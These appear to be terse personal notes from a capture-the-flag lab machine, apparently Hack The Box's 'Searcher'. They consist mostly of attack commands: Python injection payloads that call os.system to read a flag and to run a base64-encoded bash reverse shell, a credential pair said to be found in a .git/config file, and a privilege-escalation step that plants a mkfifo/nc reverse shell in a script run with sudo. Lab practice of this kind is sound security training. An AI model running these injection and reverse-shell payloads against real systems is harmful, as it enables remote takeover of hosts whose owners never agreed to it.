22 and 80

') + str(__import__('os').system('cat /home/svc/user.txt'))#

')+ str(__import__('os').system('echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4zNS8xMzM3IDA+JjE=|base64 -d|bash'))#

y enumerating the files on the remote host, we can identify the credential pair cody:jh1usoih2bkjaspwe92 stored in the /var/www/app/.git/config file. It also contains a reference to the gitea.searcher.htb subdomain.

We can try to log in over SSH as user svc with the obtained password jh1usoih2bkjaspwe92 .


# privesc

check .git in var/www/app
sudo -l
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-ps
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect

echo -en '#!/bin/bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.107 5555 > /tmp/f' > /tmp/full-checkup.sh


sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup
